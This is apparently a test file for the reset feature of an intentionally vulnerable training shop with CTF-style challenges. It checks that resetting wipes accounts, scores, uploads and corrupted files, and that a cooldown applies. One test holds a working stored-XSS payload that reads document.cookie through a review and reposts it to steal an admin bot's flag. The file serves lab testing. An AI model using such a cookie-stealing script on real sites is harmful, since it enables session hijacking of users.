// "Reset the shop" on the scoreboard: the whole site goes back to its initial state, for everyone.
const { test, before, after, beforeEach } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const path = require('path');
const { startShop } = require('../helpers/server');
const { Client } = require('../helpers/client');
const flag = require('../../config/flags');

let shop;
let config;
let cooldown;
before(async () => {
  process.env.ENABLE_BOT = '1'; // the admin bot of challenge 8, reading reviews very often
  process.env.BOT_INTERVAL_MS = '100';
  shop = await startShop();
  config = shop.config;
  cooldown = config.resetCooldownMs;
});
after(() => shop.close());
beforeEach(() => { config.resetCooldownMs = 0; });

const wait = (ms) => new Promise((r) => setTimeout(r, ms));
const as = async (username, password) => {
  const c = new Client(shop.url);
  assert.equal((await c.login(username, password)).status, 302);
  return c;
};
const reset = (client = new Client(shop.url)) => client.post('/score-board/reset', {});
const scoreboard = async (client) => (await client.get('/score-board')).text;

test('the reset erases accounts, orders, reviews and used coupons', async () => {
  const c = new Client(shop.url);
  await c.post('/register', { username: 'mallory', email: 'mallory@evil.io', password: 'secret1' });
  await c.post('/products/2/reviews', { rating: '5', comment: 'left behind' });
  await c.post('/cart/add', { productId: '16', quantity: '1' });
  await c.post('/cart/coupon', { code: 'WELCOME10' });
  assert.equal((await c.post('/checkout', {})).location, '/orders/5');

  const res = await reset();
  assert.equal(res.status, 302);
  assert.equal(res.location, '/score-board');

  const alice = await as('alice', 'alice2026!');
  assert.doesNotMatch((await alice.get('/products/2')).text, /left behind/);
  assert.equal((await alice.get('/orders/5')).status, 404);
  await alice.post('/cart/add', { productId: '16', quantity: '1' });
  await alice.post('/cart/coupon', { code: 'WELCOME10' });
  assert.match((await alice.get('/cart')).text, /WELCOME10/);
  const again = await new Client(shop.url).post('/register', { username: 'mallory', email: 'mallory@evil.io', password: 'secret1' });
  assert.equal(again.status, 302, 'the same username should be free again');
});

test('the reset logs everyone out and sets every score to zero', async () => {
  const other = await as('bob', 'B0b-the-builder');
  await other.post('/score-board', { challengeId: '0', flag: flag(0) });
  const me = new Client(shop.url);
  await me.post('/score-board', { challengeId: '1', flag: flag(1) });

  await reset(me);
  const mine = await scoreboard(me);
  assert.match(mine, /0 of 16 solved/);
  assert.match(mine, /back to its initial state/);
  assert.match(await scoreboard(other), /0 of 16 solved/);
  assert.equal((await other.get('/profile')).status, 302);
});

test('the reset repairs what a shell (challenge 3) can break', async () => {
  const c = await as('alice', 'alice2026!');
  const fd = new FormData();
  fd.append('avatar', new Blob(['x'], { type: 'image/png' }), 'a.png');
  await fetch(`${shop.url}/profile/avatar`, { method: 'POST', redirect: 'manual', headers: { Cookie: c.cookieHeader() }, body: fd });
  assert.equal(fs.readdirSync(config.uploadDir).length, 1);

  fs.rmSync(config.serverFlagFile);
  fs.writeFileSync(config.dbFile, 'garbage'.repeat(3000));
  assert.equal((await reset()).status, 302);

  assert.equal(fs.readFileSync(config.serverFlagFile, 'utf8').trim(), flag(3));
  assert.deepEqual(fs.readdirSync(config.uploadDir), []);
  const user = { username: 'after_reset', email: 'after@b.io', password: 'secret1' };
  assert.equal((await new Client(shop.url).post('/register', user)).status, 302);
});

test('the reset empties the scratch directory when there is one (container only)', async () => {
  config.scratchDir = path.join(shop.dir, 'scratch');
  fs.mkdirSync(path.join(config.scratchDir, 'deep', 'er'), { recursive: true });
  fs.writeFileSync(path.join(config.scratchDir, 'copy-of-the-flag'), flag(3));
  try {
    await reset();
    assert.deepEqual(fs.readdirSync(config.scratchDir), []);
  } finally {
    config.scratchDir = null;
  }
});

test('challenge 8 can be solved again with the same payload after a reset', async () => {
  const payload = "<script>fetch('/products/4/reviews',{method:'POST',"
    + "headers:{'Content-Type':'application/x-www-form-urlencoded'},"
    + "body:'rating=5&comment='+encodeURIComponent(document.cookie)})</script>";
  const stolen = async () => (await new Client(shop.url).get('/products/4')).text.includes(flag(8));
  const attack = async () => {
    const c = await as('bob', 'B0b-the-builder');
    await c.post('/products/4/reviews', { rating: '5', comment: payload });
    for (let i = 0; i < 60 && !(await stolen()); i++) await wait(100);
  };

  await attack();
  assert.ok(await stolen(), 'first attack');
  await reset();
  assert.equal(await stolen(), false, 'the stolen flag should be gone');
  await attack();
  assert.ok(await stolen(), 'second attack');
});

test('a second reset within five minutes is refused and changes nothing', async () => {
  assert.equal(cooldown, 5 * 60 * 1000);
  await reset();
  config.resetCooldownMs = cooldown;

  const c = new Client(shop.url);
  await c.post('/score-board', { challengeId: '0', flag: flag(0) });
  assert.equal((await reset(c)).status, 302);
  const page = await scoreboard(c);
  assert.match(page, /1 of 16 solved/);
  assert.match(page, /Try again in 5 minutes/);
});

test('the scoreboard asks for a confirmation and a plain link cannot trigger the reset', async () => {
  const c = new Client(shop.url);
  assert.match(await scoreboard(c), /<form[^>]*action="\/score-board\/reset"[^>]*data-confirm="[^"]+"/);
  assert.equal((await c.get('/score-board/reset')).status, 404);
});
